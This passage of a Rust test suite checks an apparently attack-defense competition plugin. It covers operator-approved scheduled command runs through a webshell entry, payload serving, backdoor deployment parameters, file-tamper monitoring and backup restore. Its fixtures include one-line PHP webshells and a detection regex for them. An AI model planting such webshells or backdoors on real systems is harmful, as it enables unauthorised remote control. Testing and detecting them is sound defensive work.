        r#"{"action":"schedule_save","schedule":{"sched_id":"s-c","title":"带启用位","kind":"interval","interval_secs":600,"plan_id":"pl-c","pipe_id":"p-c","target_ids":["t-x"],"enabled":true}}"#,
    );
    assert!(e.contains("enabled 必须为 false"), "got: {e}");
    let v = ok(
        &st,
        r#"{"action":"schedule_save","schedule":{"sched_id":"s-c","title":"赛点重打","kind":"interval","interval_secs":600,"plan_id":"pl-c","pipe_id":"p-c","target_ids":["t-x"],"cmd":"id -un"}}"#,
    );
    assert_eq!(v["saved"], true);
    assert_eq!(v["schedule"]["sched_id"], "s-c");
    assert_eq!(v["schedule"]["enabled"], false);
    assert_eq!(v["schedule"]["targets"], 1);

    // ---- 无批启用：拒臂文案经工具面（红线：免审自动化不存在）----
    let e = err(&st, r#"{"action":"schedule_enable"}"#);
    assert!(e.contains("缺少必填字符串参数: sched_id"), "got: {e}");
    let e = err(&st, r#"{"action":"schedule_enable","sched_id":"s-none"}"#);
    assert!(e.contains("调度不存在: s-none"), "got: {e}");
    let e = err(&st, r#"{"action":"schedule_enable","sched_id":"s-c"}"#);
    assert!(e.contains("挂靠计划未批准（status=proposed）"), "got: {e}");

    // ---- plan_approve：operator 署名必填 ----
    let e = err(&st, r#"{"action":"plan_approve","plan_id":"pl-c"}"#);
    assert!(e.contains("缺少必填字符串参数: operator"), "got: {e}");
    let e = err(
        &st,
        r#"{"action":"plan_approve","plan_id":"pl-c","operator":"  "}"#,
    );
    assert!(e.contains("operator 必填"), "got: {e}");
    let e = err(
        &st,
        r#"{"action":"plan_approve","plan_id":"pl-none","operator":"op"}"#,
    );
    assert!(e.contains("计划不存在: pl-none"), "got: {e}");
    let v = ok(
        &st,
        r#"{"action":"plan_approve","plan_id":"pl-c","operator":"op-alice"}"#,
    );
    assert_eq!(v["plan"]["status"], "approved");
    assert_eq!(v["plan"]["approved"]["operator"], "op-alice");
    assert!(
        v["plan"]["approved"]["at_ms"]
            .as_u64()
            .is_some_and(|t| t > 0)
    );
    assert_eq!(v["superseded"], serde_json::json!([]));
    let e = err(
        &st,
        r#"{"action":"plan_approve","plan_id":"pl-c","operator":"op-alice"}"#,
    );
    assert!(e.contains("仅 proposed 可批准"), "got: {e}");

    // ---- 契约缺席：启用前置拒（fail 早于第一次发车）----
    let e = err(&st, r#"{"action":"schedule_enable","sched_id":"s-c"}"#);
    assert!(e.contains("契约不存在: p-c"), "got: {e}");

    // ---- schedule_get：全量记录（列表投影没有的目标清单/命令/间隔在场）----
    let e = err(&st, r#"{"action":"schedule_get"}"#);
    assert!(e.contains("缺少必填字符串参数: sched_id"), "got: {e}");
    let v = ok(&st, r#"{"action":"schedule_get","sched_id":"s-c"}"#);
    assert_eq!(v["sched_id"], "s-c");
    assert_eq!(v["kind"], "interval");
    assert_eq!(v["plan_id"], "pl-c");
    assert_eq!(v["pipe_id"], "p-c");
    assert_eq!(v["target_ids"], serde_json::json!(["t-x"]));
    assert_eq!(v["cmd"], "id -un");
    assert_eq!(v["interval_secs"], 600);
    assert_eq!(v["enabled"], false);
    assert!(v["last_fired_ms"].is_null(), "从未发车: {v}");
    let v = ok(&st, r#"{"action":"schedule_list"}"#);
    assert_eq!(v["count"], 1);
    assert_eq!(v["enabled"], 0);
    assert_eq!(v["scheduler"]["pause"], "");
    assert!(
        v["scheduler"]["tick_ms"].as_u64().is_some_and(|t| t > 0),
        "tick_ms 在场: {v}"
    );

    // ---- 目标 + exec 入口 + 契约（手动发车真扇出面）----
    let (url, h) =
        spawn_capture_endpoint("HTTP/1.1 200 OK\r\nContent-Length: 16\r\n\r\nuid=0 OUT:gc:END");
    let v = ok(
        &st,
        r#"{"action":"target_add","name":"host-a","host":"10.0.0.7"}"#,
    );
    let tid = v["target"]["target_id"]
        .as_str()
        .expect("target_id 在场")
        .to_string();
    let exec_decl = serde_json::json!({
        "param": "cmd", "place": "query", "encode": "raw",
        "out_prefix": "OUT:", "out_suffix": ":END"
    })
    .to_string();
    let v = ok(
        &st,
        &format!(
            r#"{{"action":"entry_add","target_id":"{tid}","kind":"entry","title":"shell1","url":"{url}exec.php","exec":{exec_decl}}}"#
        ),
    );
    let eid = v["entry"]["entry_id"]
        .as_str()
        .expect("entry_id 在场")
        .to_string();
    let pipe = serde_json::json!({
        "schema_version": 1, "pipe_id": "p-c", "title": "赛点重打", "risk": "medium", "note": "",
        "steps": [{
            "step_id": "ex", "title": "e", "kind": "exec", "args": {"cmd": "{cmd}"},
            "expect": {"output_contains": ["gc"]}
        }]
    });
    let v = ok(&st, &format!(r#"{{"action":"pipe_save","pipe":{pipe}}}"#));
    assert_eq!(v["saved"], true);

    // 编辑 = 同 sched_id 重存（改指真实目标 + 全目标共用入口）。
    let sched_edit = serde_json::json!({
        "sched_id": "s-c", "title": "赛点重打", "kind": "interval", "interval_secs": 600,
        "plan_id": "pl-c", "pipe_id": "p-c", "target_ids": [tid], "entry_id": eid, "cmd": "id -un",
    });
    let v = ok(
        &st,
        &format!(r#"{{"action":"schedule_save","schedule":{sched_edit}}}"#),
    );
    assert_eq!(v["schedule"]["targets"], 1);
    assert_eq!(v["schedule"]["entry_id"], eid);

    // ---- 启用（幂等文案）→ 状态段 ----
    let v = ok(&st, r#"{"action":"schedule_enable","sched_id":"s-c"}"#);
    assert_eq!(v["schedule"]["enabled"], true);
    let v = ok(&st, r#"{"action":"schedule_enable","sched_id":"s-c"}"#);
    assert_eq!(v["note"], "已在启用中（幂等）");
    let v = ok(&st, r#"{"action":"schedule_list"}"#);
    assert_eq!(v["enabled"], 1);
    assert_eq!(v["items"][0]["entry_id"], eid);

    // 启用中：改写/移除诚实拒（先禁用）。
    let e = err(
        &st,
        &format!(r#"{{"action":"schedule_save","schedule":{sched_edit}}}"#),
    );
    assert!(e.contains("在启用中——先 schedule_disable 再改"), "got: {e}");
    let e = err(&st, r#"{"action":"schedule_remove","sched_id":"s-c"}"#);
    assert!(
        e.contains("在启用中——先 schedule_disable 再移除"),
        "got: {e}"
    );

    // ---- 手动立即发车：真扇出 → 轮询终态；不占发车记账 ----
    let v = ok(&st, r#"{"action":"schedule_run_now","sched_id":"s-c"}"#);
    let runs = v["runs"].as_array().expect("runs 在场");
    assert_eq!(runs.len(), 1, "{v}");
    assert_eq!(runs[0]["target_id"], tid);
    assert_eq!(runs[0]["entry_id"], eid);
    let run_id = runs[0]["run_id"].as_str().expect("run_id 在场").to_string();
    assert!(
        wait_until(
            || {
                let r = call_tool(
                    &st,
                    &format!(r#"{{"action":"pipe_run_get","run_id":"{run_id}"}}"#),
                );
                !r.is_error && !r.content.contains("\"status\":\"running\"")
            },
            Duration::from_secs(30),
        ),
        "运行实例 {run_id} 未在时限内离开 running 态"
    );
    let v = ok(
        &st,
        &format!(r#"{{"action":"pipe_run_get","run_id":"{run_id}"}}"#),
    );
    assert_eq!(v["status"], "done", "期望命中 → done: {v}");
    assert_eq!(v["ok"], true);
    assert_eq!(v["steps"][0]["output"], "gc", "marker 切取输出: {v}");
    let v = ok(&st, r#"{"action":"schedule_get","sched_id":"s-c"}"#);
    assert!(v["last_fired_ms"].is_null(), "手动发车不占记账: {v}");

    // ---- 禁用（幂等文案）→ 移除 → 详情缺席诚实报 ----
    let v = ok(&st, r#"{"action":"schedule_disable","sched_id":"s-c"}"#);
    assert_eq!(v["schedule"]["enabled"], false);
    let v = ok(&st, r#"{"action":"schedule_disable","sched_id":"s-c"}"#);
    assert_eq!(v["note"], "已在禁用中（幂等）");
    let v = ok(&st, r#"{"action":"schedule_remove","sched_id":"s-c"}"#);
    assert_eq!(v["removed"], true);
    let e = err(&st, r#"{"action":"schedule_get","sched_id":"s-c"}"#);
    assert!(e.contains("调度不存在: s-c"), "got: {e}");
    let e = err(&st, r#"{"action":"schedule_remove","sched_id":"s-c"}"#);
    assert!(e.contains("调度不存在: s-c"), "got: {e}");
    let e = err(&st, r#"{"action":"schedule_run_now","sched_id":"s-c"}"#);
    assert!(e.contains("调度不存在: s-c"), "got: {e}");

    // ---- 修订接管：新计划覆盖面交集 → 旧批自动撤（superseded_by 留痕）----
    let v = ok(
        &st,
        r#"{"action":"plan_save","plan":{"plan_id":"pl-c2","title":"赛点重打 v2","cover":["s-c"]}}"#,
    );
    assert_eq!(v["plan"]["status"], "proposed");
    let v = ok(
        &st,
        r#"{"action":"plan_approve","plan_id":"pl-c2","operator":"op-bob"}"#,
    );
    assert_eq!(v["superseded"], serde_json::json!(["pl-c"]));
    let v = ok(&st, r#"{"action":"plan_list"}"#);
    let items = v["items"].as_array().expect("items");
    let pl_c = items
        .iter()
        .find(|p| p["plan_id"] == "pl-c")
        .expect("pl-c 在场");
    assert_eq!(pl_c["status"], "revoked");
    assert_eq!(pl_c["revoked"]["superseded_by"], "pl-c2");
    assert_eq!(pl_c["revoked"]["reason"], "被新批准计划覆盖（修订接管）");

    // ---- plan_revoke：reason 必填；终态再撤拒 ----
    let e = err(&st, r#"{"action":"plan_revoke","plan_id":"pl-c2"}"#);
    assert!(e.contains("缺少必填字符串参数: reason"), "got: {e}");
    let e = err(
        &st,
        r#"{"action":"plan_revoke","plan_id":"pl-c2","reason":" "}"#,
    );
    assert!(e.contains("reason 必填"), "got: {e}");
    let e = err(
        &st,
        r#"{"action":"plan_revoke","plan_id":"pl-c","reason":"已撤再撤"}"#,
    );
    assert!(
        e.contains("仅 proposed/approved 可撤（当前 status=revoked）"),
        "got: {e}"
    );
    let e = err(
        &st,
        r#"{"action":"plan_revoke","plan_id":"pl-none","reason":"x"}"#,
    );
    assert!(e.contains("计划不存在: pl-none"), "got: {e}");
    let v = ok(
        &st,
        r#"{"action":"plan_revoke","plan_id":"pl-c2","reason":"作战变更"}"#,
    );
    assert_eq!(v["plan"]["status"], "revoked");
    assert_eq!(v["plan"]["revoked"]["reason"], "作战变更");

    // ---- 急停罩：批次 C 读面同样拒（插件拒绝新受理）----
    st.emergency.store(true, Ordering::SeqCst);
    for args in [
        r#"{"action":"plan_list"}"#,
        r#"{"action":"schedule_list"}"#,
        r#"{"action":"schedule_get","sched_id":"s-c"}"#,
    ] {
        let e = err(&st, args);
        assert!(e.contains("急停冻结"), "args={args} got: {e}");
    }
    st.emergency.store(false, Ordering::SeqCst);

    let _ = h.join().expect("端点线程收尾");
}

/// 载荷分发/情报库子动作分发面端到端（批次 D——工具臂契约）：payload_add
/// 入库（base64 → sha256 内容寻址；坏 base64 诚实拒）→ list → 同 id 幂等
/// 覆盖 → serve/status（欲态登记 + token/knock 在场 + serving=false——工具
/// 进程不 tick，监听归 supervisor 线程）→ serve(false) 停 → intel 全链
/// add/list/search/match/remove（双向子串命中 + 空/形态错 fingerprints 拒）
/// → Windows 形态 script_run 真实跑通（cmd /c bat 回显 marker）。
#[test]
fn payload_intel_surface_dispatch_end_to_end() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);
    let ok = |st: &PluginState, args: &str| -> serde_json::Value {
        let r = call_tool(st, args);
        assert!(!r.is_error, "args={args} 应成功: {}", r.content);
        serde_json::from_str(&r.content).unwrap_or_else(|e| panic!("payload 不可解: {e}"))
    };
    let err = |st: &PluginState, args: &str| -> String {
        let r = call_tool(st, args);
        assert!(r.is_error, "args={args} 应被拒绝: {}", r.content);
        r.content
    };

    // ---- payload_add / list：入库 + 内容寻址 + 幂等覆盖 ----
    let e = err(
        &st,
        r#"{"action":"payload_add","payload_id":"p1","content_b64":"!not-b64!"}"#,
    );
    assert!(e.contains("base64"), "got: {e}");
    let v = ok(
        &st,
        r#"{"action":"payload_add","payload_id":"p1","content_b64":"aGVsbG8=","note":"demo"}"#,
    );
    assert_eq!(v["replaced"], false);
    let sha = v["sha256"].as_str().expect("sha256 在场");
    assert_eq!(sha.len(), 64, "内容寻址 sha256 全长");
    let v = ok(
        &st,
        r#"{"action":"payload_add","payload_id":"p1","content_b64":"aGVsbG8="}"#,
    );
    assert_eq!(v["replaced"], true, "同 id 幂等覆盖");
    let v = ok(&st, r#"{"action":"payload_list"}"#);
    assert_eq!(v["count"], 1);

    // ---- serve/status：欲态登记（工具进程不 tick——serving 归 supervisor）----
    let e = err(&st, r#"{"action":"payload_serve"}"#);
    assert!(e.contains("缺少必填布尔参数: enabled"), "got: {e}");
    let v = ok(&st, r#"{"action":"payload_serve","enabled":true,"port":0}"#);
    assert_eq!(v["enabled"], true);
    let v = ok(&st, r#"{"action":"payload_status"}"#);
    assert_eq!(v["enabled"], true);
    assert_eq!(
        v["serving"], false,
        "工具进程不 tick——serving 只在 supervisor 线程置真"
    );
    assert!(
        !v["token"].as_str().unwrap_or("").is_empty(),
        "token 在场: {}",
        v
    );
    assert!(
        !v["knock_token"].as_str().unwrap_or("").is_empty(),
        "knock token 在场: {}",
        v
    );
    let v = ok(&st, r#"{"action":"payload_serve","enabled":false}"#);
    assert_eq!(v["enabled"], false);

    // ---- intel 全链：add / list / search / match / remove ----
    let e = err(&st, r#"{"action":"intel_add"}"#);
    assert!(e.contains("缺少必填对象参数: entry"), "got: {e}");
    let entry = serde_json::json!({
        "intel_id": "i-demo", "title": "示例条目",
        "fingerprints": ["demo-fp", "demo2"]
    });
    let v = ok(
        &st,
        &format!(r#"{{"action":"intel_add","entry":{}}}"#, entry),
    );
    assert_eq!(v["replaced"], false);
    let v = ok(&st, r#"{"action":"intel_list"}"#);
    assert_eq!(v["count"], 1);
    let v = ok(&st, r#"{"action":"intel_search","query":"示例"}"#);
    assert_eq!(v["count"], 1, "title 子串命中");
    let v = ok(
        &st,
        r#"{"action":"intel_match","fingerprints":["demo-fp","zzz"]}"#,
    );
    assert_eq!(v["count"], 1);
    assert_eq!(v["items"][0]["hits"], 1);
    let e = err(&st, r#"{"action":"intel_match","fingerprints":[]}"#);
    assert!(e.contains("fingerprints 为空"), "got: {e}");
    let e = err(&st, r#"{"action":"intel_match","fingerprints":"x"}"#);
    assert!(e.contains("fingerprints 必须是字符串数组"), "got: {e}");
    let v = ok(&st, r#"{"action":"intel_remove","intel_id":"i-demo"}"#);
    assert_eq!(v["removed"], true);

    // ---- script_run 工具臂（Windows 真实执行；unix 形态引擎侧测试覆盖）----
    #[cfg(windows)]
    {
        use base64::Engine as _;
        let content = "@echo off\r\necho TOOL_SCRIPT_OK\r\n";
        let b64s = base64::engine::general_purpose::STANDARD.encode(content.as_bytes());
        let v = ok(
            &st,
            &format!(r#"{{"action":"payload_add","payload_id":"t-echo","content_b64":"{b64s}"}}"#),
        );
        assert_eq!(v["replaced"], false);
        let v = ok(
            &st,
            r#"{"action":"script_run","payload_id":"t-echo","interp":"cmd","args":"/c {payload_path}","ext":"bat"}"#,
        );
        assert_eq!(v["code"], 0, "{}", v);
        assert!(
            v["output"].as_str().unwrap().contains("TOOL_SCRIPT_OK"),
            "工具臂真实执行回显: {}",
            v
        );
    }
}

/// 批次三 E 四臂分发面：lang_list / bd_site_eval / bd_deploy / capture_leverage
/// 经 call_tool 走通（参数级错误面 + 语言包/快照缺席诚实拒）。
#[test]
fn batch3e_arms_lang_bd_and_leverage_dispatch() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);
    let ok = |st: &PluginState, args: &str| -> serde_json::Value {
        let r = call_tool(st, args);
        assert!(!r.is_error, "args={args} 应成功: {}", r.content);
        serde_json::from_str(&r.content).unwrap_or_else(|e| panic!("不可解: {e}"))
    };
    let err = |st: &PluginState, args: &str| -> String {
        let r = call_tool(st, args);
        assert!(r.is_error, "args={args} 应被拒绝: {}", r.content);
        r.content
    };

    // lang_list：语言包目录缺席 = count 0 + 注记（不炸）。
    let v = ok(&st, r#"{"action":"lang_list"}"#);
    assert_eq!(v["count"], 0);
    assert!(v["notes"][0].as_str().unwrap().contains("语言包目录缺席"));

    // bd_site_eval：无快照诚实拒。
    let e = err(&st, r#"{"action":"bd_site_eval"}"#);
    assert!(e.contains("无侦察快照"), "got: {e}");

    // bd_deploy：参数级错误面（壳/口令/路径）逐层拦。
    let e = err(
        &st,
        r#"{"action":"bd_deploy","entry_id":"e1","lang":"php","path":"/tmp/g.php","pass":"abc"}"#,
    );
    assert!(e.contains("4..=64"), "got: {e}");
    let e = err(
        &st,
        r#"{"action":"bd_deploy","entry_id":"e1","lang":"php","path":"/tmp/g.php","pass":"okpass","shell":"pwsh"}"#,
    );
    assert!(e.contains("未知 shell"), "got: {e}");

    // capture_leverage：缴获缺席诚实拒。
    let e = err(&st, r#"{"action":"capture_leverage","capture_id":"cap-x"}"#);
    assert!(e.contains("缴获不存在"), "got: {e}");
}

// ---------------------------------------------------------------------------
// 防守翼批次四 A（双工具 defense 面——监控五 + 备份四）
// ---------------------------------------------------------------------------

/// defense 面单发调用薄壳（与 call_tool 同构——裸名 defense）。
fn call_defense(st: &PluginState, args_json: &str) -> native_plugin::NpToolResult {
    dispatch_tool(st, "defense", args_json)
}

/// defense 分发契约：缺 action 列全九子动作、未知 action、坏 JSON、必填
/// 参数错误面（mon_watch enabled / bk_restore paths / 越档值）、急停罩
/// defense 面结构化拒绝（与 action 面同闸同语义）。
#[test]
fn defense_dispatch_contract() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);

    // 坏 JSON。
    let r = call_defense(&st, "{broken");
    assert!(r.is_error);
    assert!(r.content.contains("args 非法 JSON"), "got: {}", r.content);

    // 缺 action：报错必须列全九子动作。
    let r = call_defense(&st, "{}");
    assert!(r.is_error);
    for a in [
        "mon_baseline",
        "mon_scan",
        "mon_status",
        "mon_watch",
        "mon_changes",
        "bk_take",
        "bk_list",
        "bk_restore",
        "bk_policy",
    ] {
        assert!(
            r.content.contains(a),
            "缺 action 报错缺子动作 {a}: {}",
            r.content
        );
    }

    // 未知 action。
    let r = call_defense(&st, r#"{"action":"nuke"}"#);
    assert!(r.is_error);
    assert!(
        r.content.contains("未知 defense action"),
        "got: {}",
        r.content
    );

    // mon_watch 必填 enabled（布尔）。
    let r = call_defense(&st, r#"{"action":"mon_watch","interval_secs":120}"#);
    assert!(r.is_error && r.content.contains("缺少必填布尔参数: enabled"));

    // 间隔越档（30..=3600）。
    let r = call_defense(
        &st,
        r#"{"action":"mon_watch","enabled":true,"interval_secs":20}"#,
    );
    assert!(
        r.is_error && r.content.contains("越档（30..=3600）"),
        "got: {}",
        r.content
    );

    // bk_restore 必填 paths。
    let r = call_defense(&st, r#"{"action":"bk_restore"}"#);
    assert!(r.is_error && r.content.contains("缺少必填数组参数: paths"));

    // bk_policy 越档（1..=50）。
    let r = call_defense(&st, r#"{"action":"bk_policy","keep":0}"#);
    assert!(r.is_error && r.content.contains("keep 越档（1..=50）"));

    // 急停罩 defense 面（与 action 面同一入口闸——双工具不分闸）。
    let estop2 = Arc::new(AtomicBool::new(true));
    let st2 = plugin_state(&env, Some(fake_llm_success), estop2.clone());
    let r = call_defense(&st2, r#"{"action":"mon_status"}"#);
    assert!(
        r.is_error && r.content.contains("急停冻结"),
        "got: {}",
        r.content
    );
    estop2.store(false, Ordering::SeqCst);
    let r = call_defense(&st2, r#"{"action":"mon_status"}"#);
    assert!(!r.is_error, "急停释放后 defense 面恢复: {}", r.content);
}

/// 防守监控全链（批次四 A 主链）：基线缺席诚实拒 → 基线采集 → 篡改检出
/// （modified + 防守语料议题落库 face=defense）→ 变化史清单 → 监控根不
/// 一致诚实拒 → 条目穿越拒绝。defense 规则面独立装载（rules/defense/）。
#[test]
fn defense_monitor_full_chain() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);

    // defense 规则面独立（同款强信号 + 混淆规则——装在 rules/defense/web.json）。
    let defense_rules = serde_json::json!({
        "rule_version": 1,
        "suggestions_vocab": ["probe", "track", "ignore"],
        "rules": [
            {"id": "s-eval-request", "layer": "strong",
             "match": {"kind": "content_regex", "value": "eval\\s*\\(\\s*\\$_(POST|GET|REQUEST)"},
             "suggestion": "probe"},
            {"id": "ob-base64", "layer": "obfuscation",
             "match": {"kind": "content_regex", "value": "base64_decode"},
             "suggestion": "track"}
        ]
    });
    std::fs::create_dir_all(env.config_dir.join("rules").join("defense")).unwrap();
    std::fs::write(
        env.config_dir
            .join("rules")
            .join("defense")
            .join("web.json"),
        defense_rules.to_string(),
    )
    .unwrap();

    // 基线缺席：mon_status 投影 null + mon_scan 诚实拒。
    let r = call_defense(&st, r#"{"action":"mon_status"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert!(v["baseline"].is_null(), "基线缺席投影 null: {}", v);
    let r = call_defense(&st, r#"{"action":"mon_scan"}"#);
    assert!(
        r.is_error && r.content.contains("监控基线缺席"),
        "got: {}",
        r.content
    );

    // 基线采集：www 两 shell 全入册（partial=0——都远小于哈希帽）。
    let r = call_defense(&st, r#"{"action":"mon_baseline"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["entries"].as_u64(), Some(2), "基线条目数: {}", v);
    assert_eq!(v["partial"].as_u64(), Some(0));

    // 篡改 shell1.php（同路径不同内容——md5 变）。
    std::fs::write(
        env.data_dir
            .parent()
            .unwrap()
            .join("www")
            .join("shell1.php"),
        "<?php eval($_REQUEST['zz']); ?>",
    )
    .unwrap();

    // 手动扫：检出 modified + 规则命中落防守语料议题。
    let r = call_defense(&st, r#"{"action":"mon_scan"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["counts"]["modified"].as_u64(), Some(1), "{}", v);
    assert_eq!(v["counts"]["added"].as_u64(), Some(0));
    assert_eq!(v["counts"]["removed"].as_u64(), Some(0));
    assert_eq!(v["modified"][0]["rel"], "shell1.php");
    assert_eq!(v["corpus"]["issues_new"].as_u64(), Some(1), "语料面: {}", v);
    assert_eq!(
        v["corpus"]["rules"].as_u64(),
        Some(2),
        "规则面装载数: {}",
        v
    );

    // 议题落共享 IssueStore——face=defense（分区：攻击翼同文件议题不被吞）。
    let r = call_tool(&st, r#"{"action":"issue_list","limit":100}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let defense_items: Vec<&serde_json::Value> = v["items"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|x| x["face"] == "defense")
        .collect();
    assert_eq!(defense_items.len(), 1, "defense 议题: {}", v);
    assert_eq!(defense_items[0]["path"], "shell1.php");
    assert_eq!(defense_items[0]["rule_id"], "s-eval-request");

    // 变化史：一条 modified。
    let r = call_defense(&st, r#"{"action":"mon_changes"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["total"].as_u64(), Some(1), "{}", v);
    assert_eq!(v["items"][0]["kind"], "modified");

    // 监控根不一致：显式根与基线根不同 = 诚实拒（同根才有篡改语义）。
    let other = env.base.join("other");
    std::fs::create_dir_all(&other).unwrap();
    let args = serde_json::json!({"action": "mon_scan", "root": other.to_string_lossy()});
    let r = call_defense(&st, &args.to_string());
    assert!(
        r.is_error && r.content.contains("与基线根"),
        "got: {}",
        r.content
    );

    // 条目穿越拒绝（bk_restore 侧 safe_rel 闸）。
    let r = call_defense(&st, r#"{"action":"bk_restore","paths":["../escape"]}"#);
    assert!(r.is_error && r.content.contains(".."), "got: {}", r.content);
    let r = call_defense(&st, r#"{"action":"bk_restore","paths":["C:\\win\\evil"]}"#);
    assert!(
        r.is_error && r.content.contains("冒号"),
        "got: {}",
        r.content
    );
}

/// 备份恢复全链（批次四 A）：缺省按基线全量落库 → 清单投影 → 篡改后按
/// 最新版本恢复写回（字节一致）→ 轮转策略落盘生效（keep=2 收缩）→ 版本
/// 不在册诚实跳过。
#[test]
fn defense_backup_full_chain() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);
    let www = env.base.join("www");
    let shell2 = www.join("shell2.php");
    let original = "<?php $x = base64_decode($_GET['d']); ?>";

    // 备份依赖基线（缺省清单=基线条目）——先采基线。
    let r = call_defense(&st, r#"{"action":"mon_baseline"}"#);
    assert!(!r.is_error, "got: {}", r.content);

    // 缺省全量备份：两 shell 均非空 → taken_count == 2。
    let r = call_defense(&st, r#"{"action":"bk_take"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["taken_count"].as_u64(), Some(2), "{}", v);
    assert_eq!(v["skipped"].as_array().unwrap().len(), 0);
    assert_eq!(v["policy_keep"].as_u64(), Some(5), "缺省保留 5 版: {}", v);

    // 清单：两条目各 1 版。
    let r = call_defense(&st, r#"{"action":"bk_list"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).expect("bk_list 载荷必须可解");
    assert_eq!(v["total"].as_u64(), Some(2), "{}", v);
    assert_eq!(v["items"][0]["versions"].as_array().unwrap().len(), 1);
    assert_eq!(v["policy"]["keep"].as_u64(), Some(5));

    // 篡改 shell2.php 后恢复写回（缺省最新版本）——字节一致。
    std::fs::write(&shell2, "TAMPERED").unwrap();
    let r = call_defense(&st, r#"{"action":"bk_restore","paths":["shell2.php"]}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["restored_count"].as_u64(), Some(1), "{}", v);
    assert_eq!(
        std::fs::read_to_string(&shell2).unwrap(),
        original,
        "恢复写回必须字节一致"
    );

    // 轮转策略：落盘 keep=2 → 后续备份收缩到 2 版。
    let r = call_defense(&st, r#"{"action":"bk_policy","keep":2}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["policy"]["keep"].as_u64(), Some(2));
    // 两轮追加备份（v2/v3）——keep=2 下 v1 被轮转排出。轮间显式间隔：
    // 版本号 = ts 毫秒，快机上连续三发可落同一毫秒 → 版本坍缩 → rotated=0
    //（Linux 联调实录）；3ms 间隔保证版本单调可分。
    std::thread::sleep(std::time::Duration::from_millis(3));
    let r = call_defense(&st, r#"{"action":"bk_take","paths":["shell2.php"]}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["taken_count"].as_u64(), Some(1), "{}", v);
    std::thread::sleep(std::time::Duration::from_millis(3));
    let r = call_defense(&st, r#"{"action":"bk_take","paths":["shell2.php"]}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["taken_count"].as_u64(), Some(1));
    assert_eq!(
        v["rotated"].as_u64(),
        Some(1),
        "keep=2 第三轮轮转 1 版: {}",
        v
    );
    let r = call_defense(&st, r#"{"action":"bk_list"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let item = v["items"]
        .as_array()
        .unwrap()
        .iter()
        .find(|x| x["rel"] == "shell2.php")
        .expect("shell2.php 条目在册");
    assert_eq!(
        item["versions"].as_array().unwrap().len(),
        2,
        "keep=2 收缩生效: {}",
        item
    );

    // 策略只读形态（keep 缺席）。
    let r = call_defense(&st, r#"{"action":"bk_policy"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["policy"]["keep"].as_u64(), Some(2));

    // 版本不在册：诚实跳过（不猜最近可用）。
    let r = call_defense(
        &st,
        r#"{"action":"bk_restore","paths":["shell2.php"],"version":999}"#,
    );
    assert!(!r.is_error, "版本不在册是 skip 不是工具错: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["restored_count"].as_u64(), Some(0));
    assert!(
        v["skipped"][0]["reason"]
            .as_str()
            .unwrap()
            .contains("999 不在册"),
        "{}",
        v
    );
}

/// 巡逻欲态契约（watch.json 单一欲态真相源）：启停往返 + 间隔沿用现有 +
/// mon_status 投影一致。
#[test]
fn defense_watch_state_roundtrip() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);

    // 初态：未配置 → mon_status.watch null。
    let r = call_defense(&st, r#"{"action":"mon_status"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert!(v["watch"].is_null(), "初态 watch null: {}", v);

    // 启用（interval 120）→ watch.json 落盘 + 投影一致。
    let r = call_defense(
        &st,
        r#"{"action":"mon_watch","enabled":true,"interval_secs":120}"#,
    );
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["watch"]["enabled"], true);
    assert_eq!(v["watch"]["interval_secs"].as_u64(), Some(120));
    assert!(v["note"].as_str().unwrap().contains("巡逻已启用"));

    // 缺席 interval = 沿用现有（120 不漂移成缺省 60）。
    let r = call_defense(&st, r#"{"action":"mon_watch","enabled":true}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["watch"]["interval_secs"].as_u64(), Some(120), "{}", v);

    // mon_status 投影与欲态一致。
    let r = call_defense(&st, r#"{"action":"mon_status"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["watch"]["enabled"], true);
    assert_eq!(v["watch"]["interval_secs"].as_u64(), Some(120));

    // 停用。
    let r = call_defense(&st, r#"{"action":"mon_watch","enabled":false}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["watch"]["enabled"], false);
    assert!(v["note"].as_str().unwrap().contains("已停"));

    // 变化史窗口参数：空史投影（total 0）。
    let r = call_defense(&st, r#"{"action":"mon_changes","limit":10,"offset":0}"#);
